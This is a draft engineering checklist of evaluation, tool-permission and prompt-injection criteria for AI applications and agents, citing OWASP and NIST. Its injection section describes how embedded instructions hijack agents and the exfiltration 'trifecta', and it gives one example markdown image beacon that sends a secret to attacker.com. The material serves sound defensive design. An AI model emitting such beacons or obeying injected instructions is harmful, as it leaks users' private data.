---
title: "Criteria: AI Applications and Agents (AIA — Full Checklist)"
document_type: reference
category: "01-development-and-engineering"
status: proposed
owner: null
last_reviewed: null
related_documents:
  - "./README.md"
  - "../types/ai-agents.md"
  - "../modules/ai-features.md"
  - "../../02-service-specialties/ai-applications-and-agents.md"
  - "../../04-engineering-standards/llmops-and-model-governance.md"
  - "../../04-engineering-standards/rag-and-retrieval-systems.md"
  - "../../../../research/rn-01-owasp-llm-top-10.md"
  - "../../../../research/rn-01-nist-ai-rmf-governance.md"
---

# Criteria: AI Applications and Agents (`AIA`)

> [!NOTE]
> **Candidate Practice / Proposed Scaffolding (DRAFT):** Background criteria for [`../types/ai-agents.md`](../types/ai-agents.md). **Stage 1 Pilot** covers Sections 3 (`AIA-EVL`), 5 (`AIA-TLS`), and 6 (`AIA-INJ`). Remaining sections will be added in Stage 2. Not approved agency policy until marked `status: approved`.

---

## Section 3: Evaluation (`AIA-EVL`)

### AIA-EVL.01 - Test set built from real or realistic examples, including hard cases, edge cases, and attempts to misuse the system
- **Tag:** M — Prevents shipping an AI system validated only on happy-path demos that fail on messy real-world inputs.
- **Why required:** Cherry-picked demo prompts hide formatting quirks, ambiguous user requests, and adversarial inputs; without a representative test set including edge and misuse cases, regressions reach production undetected.
- **Satisfied when:** A versioned evaluation dataset file exists in the repository (or evaluation store) containing representative inputs, expected outputs/rubrics, edge cases, and misuse cases derived from client domain examples (`AIA-SCP.01`).
- **Reference values:** NIST AI RMF 1.0 (`MEASURE 2.5`, `MEASURE 2.6`) (`https://www.nist.gov/itl/ai-risk-management-framework`, NIST, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Minimum dataset size and domain case mix per project risk tier (Development with client).
- **N/A when:** Never N/A for AI applications or agents.
- **See also:** Parallels `MOD-AI.08` ([`../modules/ai-features.md`](../modules/ai-features.md)) and `AIA-AGT.04` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2, "Evaluation & Release Gates"). Confidence: `REPO`.

### AIA-EVL.02 - Pass criteria written down and agreed with the client before the build is judged
- **Tag:** M — Prevents subjective post-build disputes over whether probabilistic AI output quality is "good enough".
- **Why required:** Because AI outputs vary across runs, evaluating without pre-agreed pass thresholds leads to endless tuning cycles or client acceptance disputes.
- **Satisfied when:** Written acceptance metrics and minimum pass thresholds (e.g., task accuracy, citation faithfulness, refusal accuracy on out-of-scope inputs) are documented in the project evaluation spec and confirmed in writing by the client before release judging.
- **Reference values:** NIST AI RMF 1.0 (`GOVERN 1.3`, `MEASURE 2.1`) (`https://www.nist.gov/itl/ai-risk-management-framework`, NIST, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Exact pass thresholds and metrics per use case (Client with Development).
- **N/A when:** Never N/A for AI applications or agents.
- **See also:** Connects to `AIA-SCP.05` and `CORE-UAT.01` ([`../core.md`](../core.md)).
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2 & 5); `04-engineering-standards/llmops-and-model-governance.md` (Sec 2). Confidence: `REPO`.

### AIA-EVL.03 - Evaluations re-run on every change to a prompt, model, tool, or retrieval setting, with results kept
- **Tag:** M — Catches silent quality regressions when prompts, model versions, tool schemas, or chunking settings change.
- **Why required:** Small prompt edits or model upgrades frequently fix one failure mode while breaking three others; without re-running and storing evaluation results, regressions go unnoticed until users report them.
- **Satisfied when:** Evaluation runs execute on every PR/release modifying prompts, models, tools, or retrieval settings (via CI or documented pre-merge script), and historical run scores/reports are archived with the Git commit SHA.
- **Reference values:** `04-engineering-standards/llmops-and-model-governance.md` (Sec 2, "Evaluation & Release Gates").
- **Decide per project:** Whether full eval suite runs on every PR vs. nightly + release gate based on token cost (Development).
- **N/A when:** Never N/A for production AI systems.
- **See also:** Tightens `MOD-AI.12` (`O` in `modules/ai-features.md` -> `M` here).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2). Confidence: `REPO`.

### AIA-EVL.04 - Results reviewed by a person on a sample, not only by automatic scoring
- **Tag:** M — Catches subtle tone, hallucination, or domain-logic errors that automated string/LLM scorers miss.
- **Why required:** Automated metrics (exact match, cosine similarity, or LLM-as-judge) can score fluent hallucinations or unsafe nuances as passing; human spot-review calibrates whether scores reflect real-world quality.
- **Satisfied when:** A named reviewer inspects a defined sample of evaluation outputs (including passing and failing cases) before release and records brief calibration notes confirming automated scores align with human judgment.
- **Reference values:** NIST AI RMF 1.0 (`MEASURE 2.5`) (`https://www.nist.gov/itl/ai-risk-management-framework`, NIST, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Sample size and reviewer role per release (Development with Project Delivery).
- **N/A when:** Purely deterministic schema-extraction tasks where automated exact-match assertions verify 100% of outputs.
- **See also:** Connects to `AIA-EVL.09`.
- **Basis:** `GAP: repo is silent` on mandatory human sample calibration of evals; verified at NIST AI RMF (`MEASURE 2.5`). Confidence: `EXTERNAL`.

### AIA-EVL.05 - Failures grouped by type so fixes target causes
- **Tag:** M — Prevents blind prompt-tweaking by separating retrieval, tool-selection, formatting, and reasoning failures.
- **Why required:** Tweaking system prompts to fix a retrieval failure or tool-schema bug wastes effort and destabilizes working behaviors.
- **Satisfied when:** Evaluation failure reports categorize failed cases by root-cause bucket (e.g., retrieval miss, wrong tool/args, schema error, hallucination, refusal failure) before fixes are applied.
- **Reference values:** none
- **Decide per project:** Failure taxonomy labels suited to the app architecture (Development).
- **N/A when:** Evaluation suite passes 100% of cases with zero failures.
- **See also:** Connects to `AIA-RAG.04` (retrieval vs. generation separation).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2, "RAG Evaluation"). Confidence: `REPO`.

### AIA-EVL.06 - Evaluation examples kept separate from the examples used to write or tune prompts
- **Tag:** M — Prevents overfitting prompts to test cases and preserves an honest measure of generalization.
- **Why required:** Including test cases inside few-shot prompt examples or tuning exclusively against the final benchmark inflates scores while hiding failures on unseen user inputs.
- **Satisfied when:** Prompt few-shot examples and development/tuning examples are stored separately from the held-out evaluation dataset, with zero exact-input overlap verified by diff/script.
- **Reference values:** none
- **Decide per project:** Split ratio or refresh cadence for held-out evaluation sets (Development).
- **N/A when:** Zero-shot systems with no few-shot examples and fewer than 10 fixed deterministic test cases.
- **See also:** Connects to `AIA-PRM.04`.
- **Basis:** `GAP: repo is silent` on train/prompt vs. eval split hygiene; standard ML evaluation practice. Confidence: `EXTERNAL`.

### AIA-EVL.07 - Tool use evaluated: right tool chosen, right arguments, sensible stopping
- **Tag:** C:TOOLS — Verifies that an agent selects valid tools, passes accurate arguments, and stops instead of looping or calling extra tools.
- **Why required:** An agent can produce a plausible final text answer while calling the wrong tool, passing malformed arguments, or spinning through unnecessary tool calls.
- **Satisfied when:** Tool-use evaluation cases assert expected tool name(s), valid argument schemas/values, and termination within the step budget (`AIA-TLS.05`), with pass/fail results recorded.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM06: Excessive Agency`) (`https://genai.owasp.org/llmrisk/llm062025-excessive-agency/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Expected tool-call trajectories and step-budget limits for benchmark tasks (Development).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Connects to `AIA-TLS.02` and `AIA-TLS.05`.
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2 & 5). Confidence: `REPO`.

### AIA-EVL.08 - Retrieval quality and answer grounding measured separately (see Section 7)
- **Tag:** C:RAG — Isolates whether wrong RAG answers stem from bad document retrieval or ungrounded generation.
- **Why required:** Measuring only end-to-end answer quality hides whether the retriever fetched irrelevant chunks or the model ignored the retrieved context.
- **Satisfied when:** RAG evaluation records separate scores for retrieval relevance (right source chunks fetched) and answer faithfulness/grounding (claims supported by retrieved chunks) on the evaluation set (`AIA-RAG.04`).
- **Reference values:** `04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2, "RAG Triad").
- **Decide per project:** Minimum retrieval recall/precision and faithfulness thresholds (Client with Development).
- **N/A when:** `RAG` flag is off.
- **See also:** Connects to `AIA-RAG.04` and `AIA-RAG.04` in [`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/rag-and-retrieval-systems.md` (Sec 2). Confidence: `REPO`.

### AIA-EVL.09 - An AI judge used for scale, with its scores checked against human judgement first
- **Tag:** O — Enables fast regression scoring across large eval sets once calibrated against human reviewers.
- **Why worth doing:** Manual grading of hundreds of open-ended responses slows down iteration; an LLM judge scales scoring if calibrated first.
- **Do it when:** Evaluation set exceeds manual grading capacity across frequent prompt/model iterations.
- **Satisfied when:** Automated LLM-judge agreement rate is measured against human labels on a calibration sample before relying on judge scores for release gating.
- **See also:** `AIA-EVL.04` (human sample review).
- **Basis:** `GAP: repo is silent` on LLM-as-judge calibration. Confidence: `EXTERNAL`.

### AIA-EVL.10 - Evaluation set grows from real production failures
- **Tag:** O — Turns production edge cases and user-reported mistakes into permanent regression tests.
- **Why worth doing:** Real users discover phrasing and edge cases that synthetic test sets miss.
- **Do it when:** Live AI application receives recurring user traffic or flagged bad answers (`AIA-PRV.06`, `AIA-HUM.04`).
- **Satisfied when:** De-identified/sanitized production failure cases are added to the versioned evaluation dataset during maintenance cycles.
- **See also:** `AIA-HUM.04` and `AIA-HUM.07`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2). Confidence: `REPO`.

---

## Section 5: Tools and actions (`AIA-TLS`)

### AIA-TLS.01 - Every tool listed with its purpose and the least permission it needs, separating read-only from changing tools
- **Tag:** C:TOOLS — Prevents giving an agent broad write/delete/admin credentials when a read-only or scoped tool is all it needs (`OWASP LLM06`).
- **Why required:** Bundling read and write operations under one privileged API token means any prompt injection or reasoning mistake can mutate or delete production data.
- **Satisfied when:** A tool inventory table in the repo lists every agent tool, its purpose, read-only vs. state-changing classification, and the exact scoped credential/role it uses (zero shared admin credentials).
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM06: Excessive Agency`) (`https://genai.owasp.org/llmrisk/llm062025-excessive-agency/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Exact tool list and permission scopes per agent role (Development with client).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Tightens `MOD-AI.04` ([`../modules/ai-features.md`](../modules/ai-features.md)).
- **Basis:** `categories/01-development-and-engineering/open-questions.md` (`ENG-Q19`); `research/rn-01-owasp-llm-top-10.md` (`LLM06`). Confidence: `REPO`.

### AIA-TLS.02 - Every tool call validated in code (format and business rules) before it runs; the model's request is never trusted as is
- **Tag:** C:TOOLS — Blocks malformed, out-of-range, or injection-manipulated tool arguments before they hit databases or external APIs.
- **Why required:** Models can hallucinate IDs, negative amounts, or SQL/path-traversal payloads inside tool-call JSON; executing model arguments unchecked turns LLM errors into backend exploits.
- **Satisfied when:** Every tool handler validates arguments against a strict type schema AND server-side business/authorization rules (e.g., ownership check, allowed enum values, positive bounds) before executing, verified by unit tests (`AIA-TST.02`).
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM05: Improper Output Handling`, `LLM06: Excessive Agency`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Business-rule bounds per tool (Development).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Parallels `AIA-AGT.02` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)) and `MOD-API.02` ([`../modules/backend-and-apis.md`](../modules/backend-and-apis.md)).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `validation-across-lifecycle.md` (Sec 2). Confidence: `REPO`.

### AIA-TLS.03 - Credentials held by the tool layer, never visible to the model
- **Tag:** C:TOOLS — Stops prompt-extraction or jailbreak attacks from leaking API keys, OAuth tokens, or DB passwords in model output.
- **Why required:** Anything placed in the system prompt, tool descriptions, or model-readable context can be extracted by users via prompt injection (`OWASP LLM07: System Prompt Leakage`).
- **Satisfied when:** Code inspection confirms all API keys, OAuth tokens, and DB connection strings are injected strictly inside server-side tool execution code and never appear in prompts, tool schemas, or model-visible tool error messages.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM07: System Prompt Leakage`, `LLM02: Sensitive Information Disclosure`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** none
- **N/A when:** `TOOLS` flag is off.
- **See also:** Connects to `AIA-PRM.02` and `CORE-SEC.07` ([`../core.md`](../core.md)).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/environments-configuration-and-secrets.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md`. Confidence: `REPO`.

### AIA-TLS.04 - Allow-lists for destinations the tools may reach (domains, addresses, tables, folders)
- **Tag:** C:TOOLS — Prevents SSRF, unauthorized email/webhook exfiltration, or arbitrary table/file access via tool parameters.
- **Why required:** An open-ended `fetch_url`, `send_email`, or `query_table` tool lets prompt injection exfiltrate internal data to attacker domains or read restricted tables.
- **Satisfied when:** Network/file/DB tools enforce explicit allow-lists (approved hostnames/IPs with private-IP blocking, allowed tables/views, or allowed storage prefixes) in server code, tested with disallowed-target negative tests.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01`, `LLM06`); `CORE-SEC.12` (SSRF).
- **Decide per project:** Approved domains, recipient patterns, tables, and folders per tool (Development with client).
- **N/A when:** `TOOLS` flag is off or tools have fixed hardcoded endpoints with zero target parameters.
- **See also:** Tightens `CORE-SEC.12` (SSRF) and connects to `AIA-INJ.04`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `open-questions.md` (`ENG-Q19`). Confidence: `REPO`.

### AIA-TLS.05 - Limits on steps per run, time per run, and calls per tool, so a loop cannot run forever
- **Tag:** C:TOOLS — Prevents runaway agent retry loops from exhausting API budgets or hanging worker processes (`OWASP LLM10`).
- **Why required:** Failing tools or ambiguous reasoning can trap an agent in an infinite tool-calling loop, generating massive token bills and tying up compute.
- **Satisfied when:** Orchestrator code enforces hard `max_steps`, per-run timeout, and per-tool call caps, and an automated test simulating repeated tool failures confirms clean termination with a bounded-stop result.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM10: Unbounded Consumption`) (`https://genai.owasp.org/llmrisk/llm102025-unbounded-consumption/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** `max_steps`, per-run timeout, and per-tool call caps (Development).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Parallels `AIA-AGT.01` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)) and `AIA-REL.03`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM10`). Confidence: `REPO`.

### AIA-TLS.06 - Tool failures handled without blind retries or invented results
- **Tag:** C:TOOLS — Stops agents from hammering failing APIs or fabricating success when a tool returns an error.
- **Why required:** Returning raw stack traces or vague errors to a model can cause it to retry endlessly or tell the user an action succeeded when it actually failed.
- **Satisfied when:** Tool wrappers return structured, bounded error states (distinguishing retryable transient errors from permanent errors), enforce retry limits with backoff, and prompt/orchestrator rules instruct the model to report tool failure honestly.
- **Reference values:** `04-engineering-standards/reliability-and-resilience.md` (Sec 2, bounded retries with jitter).
- **Decide per project:** Retry count and user-facing fallback behavior per tool (Development).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Connects to `CORE-REL.01`–`02` and `AIA-HUM.02`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/reliability-and-resilience.md` (Sec 2). Confidence: `REPO`.

### AIA-TLS.07 - Every tool call logged with its inputs, outputs, time, and who or what triggered it
- **Tag:** C:TOOLS — Provides forensic traceability for every external read or write performed by an agent.
- **Why required:** Without structured tool-call logs, teams cannot debug agent mistakes, trace data leaks, or prove what an autonomous run modified.
- **Satisfied when:** Every tool invocation writes a structured audit record containing timestamp, run/trace ID, triggering user/session/tenant ID, tool name, sanitized inputs, and output status/summary (with secrets/PII redacted per `AIA-PRV.02`).
- **Reference values:** `04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `observability-and-operational-readiness.md` (Sec 2).
- **Decide per project:** Audit log retention period and PII redaction rules (Development with Legal).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Parallels `AIA-AGT.03` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)) and `AIA-OBS.01`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2). Confidence: `REPO`.

### AIA-TLS.08 - A switch exists to stop the agent immediately
- **Tag:** C:TOOLS — Gives operators an instant kill switch to halt misbehaving or runaway agent executions in production.
- **Why required:** If a prompt bug or attack triggers harmful tool calls across users, waiting for a full code redeploy leaves the system exposed during the incident window.
- **Satisfied when:** An operational feature flag / kill switch (env config, database flag, or admin control) disables agent execution or tool invocation immediately without a code deploy, verified in staging and documented in `AIA-HND.04`.
- **Reference values:** `04-engineering-standards/ci-cd-and-release-engineering.md` (Sec 2, feature flags/kill switches).
- **Decide per project:** Who is authorized to trigger the kill switch and fallback UX shown to users (Development with Project Delivery).
- **N/A when:** `TOOLS` flag is off.
- **See also:** Connects to `AIA-HND.04` and `AIA-OBS.05`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/ci-cd-and-release-engineering.md` (Sec 2). Confidence: `REPO`.

### AIA-TLS.09 - Irreversible or high-impact actions (payments, deletions, external messages, changes to records) need human approval, with the list agreed per project
- **Tag:** C:WRITE — Prevents autonomous AI mistakes or prompt injections from executing irreversible financial, deletion, or external-communication actions.
- **Why required:** Even well-prompted models misinterpret edge cases or fall for indirect prompt injection (`OWASP LLM06`); requiring explicit human confirmation before high-impact mutations eliminates unreviewed side effects.
- **Satisfied when:** The project's high-impact action list is documented (`Project decisions` table), execution pauses at a human approval gate showing the exact action parameters, and tests verify rejection/timeout cancels the action.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM06: Excessive Agency`) (`https://genai.owasp.org/llmrisk/llm062025-excessive-agency/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Exact list of actions requiring human approval (Client and Legal).
- **N/A when:** `WRITE` flag is off (read-only tools only).
- **See also:** Tightens `MOD-AI.04` and `AIA-ARC.03` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)); connects to `AIA-HUM.01`.
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2–4); `open-questions.md` (`ENG-Q19`). Confidence: `REPO`.

### AIA-TLS.10 - Actions safe to repeat or protected from duplication
- **Tag:** C:WRITE — Prevents double charges, duplicate emails, or duplicate CRM records when an agent retries a tool call.
- **Why required:** Network timeouts or model retries often re-emit the same write tool call; without idempotency keys or deduplication checks, one user request produces multiple mutations.
- **Satisfied when:** State-changing tools use idempotency keys (per run/action ID) or check-before-write deduplication, verified by an integration test firing the same tool call twice.
- **Reference values:** `04-engineering-standards/reliability-and-resilience.md` (Sec 2, "Idempotency").
- **Decide per project:** Idempotency key TTL window per action type (Development).
- **N/A when:** `WRITE` flag is off.
- **See also:** Parallels `CORE-REL.03` and `MOD-API.15`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/reliability-and-resilience.md` (Sec 2). Confidence: `REPO`.

### AIA-TLS.11 - A dry-run mode shows what would happen before it does
- **Tag:** C:WRITE — Enables safe staging verification and shadow testing of write actions without mutating real external systems.
- **Why required:** Testing write-capable agents directly against live CRMs, emailers, or payment APIs risks corrupting production data or spamming real customers.
- **Satisfied when:** Write tools support a `dry_run` / simulation mode (or sandbox target) that logs the exact payload that would be sent without executing the external mutation, used during `AIA-TST.06` shadow rollout.
- **Reference values:** none
- **Decide per project:** Whether dry-run preview is also exposed to end users before approval (Development with client).
- **N/A when:** `WRITE` flag is off.
- **See also:** Supports `AIA-TST.06` (suggestion-only / shadow rollout).
- **Basis:** `GAP: repo is silent` on agent dry-run mode. Confidence: `EXTERNAL`.

### AIA-TLS.12 - Spending, sending, or change limits per run and per day
- **Tag:** C:WRITE — Caps financial loss, spam volume, or mass-record corruption if an agent malfunctions or is abused.
- **Why required:** Without hard quantitative caps on writes/sends/spend, a misbehaving loop or compromised session can issue hundreds of refunds, emails, or API purchases in minutes.
- **Satisfied when:** Server-side code enforces per-run and per-day caps on write tool invocations, monetary totals, and outbound message counts, rejecting excess calls and triggering an alert (`AIA-OBS.03`).
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM10: Unbounded Consumption`) (`https://genai.owasp.org/llmrisk/llm102025-unbounded-consumption/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Maximum spend, send, and mutation counts per run and per day (Client and Finance).
- **N/A when:** `WRITE` flag is off.
- **See also:** Connects to `AIA-REL.03` (token cost limits).
- **Basis:** `categories/01-development-and-engineering/open-questions.md` (`ENG-Q21`); `research/rn-01-owasp-llm-top-10.md`. Confidence: `REPO`.

### AIA-TLS.13 - Code the AI writes or runs executes in an isolated environment with no access to secrets or production
- **Tag:** C:TOOLS — Contains arbitrary code execution (`RCE`) if the model writes or runs code in response to user prompts.
- **Why required:** Executing LLM-generated Python/JS/shell directly in the application host process allows trivial reading of environment secrets, local files, and production databases.
- **Satisfied when:** Any AI-generated code execution runs inside an ephemeral, network-restricted container/microVM/sandbox with zero host filesystem mounts, zero production credentials, and strict CPU/memory/time limits.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM05`, `LLM06`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Sandbox runtime technology (Development).
- **N/A when:** `TOOLS` flag is off or the system never executes AI-generated code or dynamic queries.
- **See also:** Parallels `AIA-AGT.02` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `open-questions.md` (`ENG-Q19`). Confidence: `REPO`.

### AIA-TLS.14 - Undo available for actions that can be reversed
- **Tag:** O — Allows fast recovery from non-destructive AI mistakes without manual support intervention.
- **Why worth doing:** Users trust AI assistants more when accidental record edits or drafts can be reverted in one click.
- **Do it when:** Agent modifies reversible user records (tags, statuses, drafts, calendar events).
- **Satisfied when:** Activity log (`AIA-HUM.03`) or UI action toast provides a working revert/undo action restoring the prior state.
- **See also:** `AIA-HUM.03` and `AUT-REC.02` (`types/automation-and-business-systems.md`).
- **Basis:** `GAP: repo is silent` on agent undo mechanisms. Confidence: `EXTERNAL`.

### AIA-TLS.15 - Per-user permissions mirrored so the agent never has more access than the person using it
- **Tag:** O — Prevents confused-deputy privilege escalation where a low-privilege user asks the agent to read or change admin-only data.
- **Why worth doing:** Running tools under a global service account lets any authenticated user query records they cannot access directly in the UI.
- **Do it when:** Application has multiple user roles or tenant permissions (`ACCOUNTS` / `MULTITENANT`).
- **Satisfied when:** Tool calls execute using the requesting user's scoped token or pass `user_id` + role checks through the same authorization layer as user-initiated API requests.
- **See also:** `AIA-INJ.05` and `MOD-API.01`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2, Broken Access Control). Confidence: `REPO`.

---

## Section 6: Prompt injection and untrusted content (`AIA-INJ`)

### AIA-INJ.01 - All retrieved documents, web pages, emails, uploads, tool results, and user messages treated as untrusted content, not as instructions
- **Tag:** C:UNTRUSTED — Addresses `OWASP LLM01: Prompt Injection` by preventing external text from overriding system instructions.
- **Why required:** Attackers embed hidden instructions inside emails, PDFs, web pages, or support tickets; if the model treats retrieved or external text as trusted commands, it can be hijacked (indirect prompt injection).
- **Satisfied when:** System instructions explicitly delimit and mark retrieved/external/user content as untrusted data (`AIA-PRM.03`), and tool/security boundaries do not rely on model instruction-following alone (`AIA-INJ.02`–`05`).
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01: Prompt Injection`) (`https://genai.owasp.org/llmrisk/llm012025-prompt-injection/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Delimiter/framing convention for untrusted content (Development).
- **N/A when:** `UNTRUSTED` flag is off (system processes only fixed internal developer-authored text).
- **See also:** Tightens `MOD-AI.03` and connects to `AIA-PRM.03`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM01`). Confidence: `REPO`.

### AIA-INJ.02 - No important or irreversible action triggered by untrusted content alone
- **Tag:** C:UNTRUSTED — Ensures indirect prompt injection in an email, ticket, or webpage cannot trigger payments, deletions, or external sends without human/rule checks.
- **Why required:** When an autonomous workflow reads an external document and immediately invokes a write tool without deterministic rules or human confirmation, a single malicious input causes real-world harm.
- **Satisfied when:** Architecture review and tests confirm any workflow ingesting `UNTRUSTED` inputs gates write/irreversible tools behind deterministic authorization/business-rule checks or explicit human approval (`AIA-TLS.09`).
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01`, `LLM06`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** List of actions gated from untrusted-only triggers (Client and Legal).
- **N/A when:** `UNTRUSTED` flag is off or system has zero write/external-action tools.
- **See also:** Connects to `AIA-TLS.09` and `AUT-AIS.02` (`types/automation-and-business-systems.md`).
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2–4); `research/rn-01-owasp-llm-top-10.md`. Confidence: `REPO`.

### AIA-INJ.03 - The system is checked for the dangerous combination of private data access, untrusted input, and external communication, and one of the three is removed or controlled
- **Tag:** C:UNTRUSTED — Breaks the "lethal trifecta" that enables silent data exfiltration via prompt injection.
- **Why required:** Any agent that simultaneously (1) reads private data, (2) processes untrusted external content, and (3) can communicate externally (email, HTTP fetch, markdown image links) can be tricked into exfiltrating private data.
- **Satisfied when:** A brief architecture security note explicitly maps the three legs (private data access, untrusted input, external egress) and documents which leg is removed or strictly gated (e.g., no arbitrary outbound egress + human approval on external sends + strict output allow-list).
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01: Prompt Injection`, `LLM02: Sensitive Information Disclosure`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Which of the three legs is removed or gated for the product's use case (Development with Legal/client).
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-INJ.04` and `AIA-TLS.04`.
- **Basis:** `GAP: repo is silent` on the explicit three-leg exfiltration check; verified at OWASP LLM Top 10 (`LLM01`/`LLM02`). Confidence: `EXTERNAL`.

### AIA-INJ.04 - Ways to send data out limited (outbound destination allow-lists, no automatically loaded links or images built from model output)
- **Tag:** C:UNTRUSTED — Blocks silent exfiltration via markdown image beacons (`![img](https://attacker.com/?q=secret)`) or arbitrary webhook/email calls.
- **Why required:** Even without write tools, rendering unvalidated model-generated external image URLs or link previews in a web/chat UI automatically sends browser HTTP requests containing leaked context to attacker servers.
- **Satisfied when:** UI markdown/HTML renderer strips or blocks external images/auto-fetched links from model output (or restricts to allow-listed first-party domains), and outbound tool/API calls enforce `AIA-TLS.04` destination allow-lists.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM05: Improper Output Handling`) (`https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Allowed media/link domains in chat UI rendering (Development).
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-TLS.04` and `AIA-INJ.08`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM05`). Confidence: `REPO`.

### AIA-INJ.05 - Damage from a successful attack limited by least-privilege tools and per-user access
- **Tag:** C:UNTRUSTED — Provides defense-in-depth containment when a novel prompt injection bypasses prompt-level defenses.
- **Why required:** Prompt-level defenses are probabilistic and can be bypassed; deterministic authorization and least-privilege tool scoping ensure a successful injection cannot access other users' or tenants' data.
- **Satisfied when:** Tool execution and RAG retrieval enforce per-user/per-tenant authorization (`AIA-RAG.05`, `AIA-TLS.01`, `AIA-TLS.15`) independently of the LLM's reasoning, verified by cross-user/cross-tenant negative tests.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM01`, `LLM06`) (`https://owasp.org/www-project-top-10-for-large-language-model-applications/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** none
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-TLS.01`, `AIA-TLS.15`, and `AIA-RAG.05`.
- **Basis:** `categories/01-development-and-engineering/02-service-specialties/ai-applications-and-agents.md` (Sec 2); `security-and-privacy-engineering.md` (Sec 2). Confidence: `REPO`.

### AIA-INJ.06 - Direct and indirect injection attempts included in the evaluation set and in the pre-launch attack test
- **Tag:** C:UNTRUSTED — Verifies prompt-injection controls empirically against concrete attack payloads before go-live.
- **Why required:** Controls that are only designed on paper often fail against real indirect payloads hidden in PDFs, emails, or HTML comments.
- **Satisfied when:** The evaluation dataset (`AIA-EVL.01`) and pre-launch attack test (`AIA-TST.03`) include both direct user-prompt overrides and indirect injection payloads inside retrieved/uploaded content, with pass results recorded.
- **Reference values:** `04-engineering-standards/llmops-and-model-governance.md` (Sec 2, "Evaluation & Release Gates").
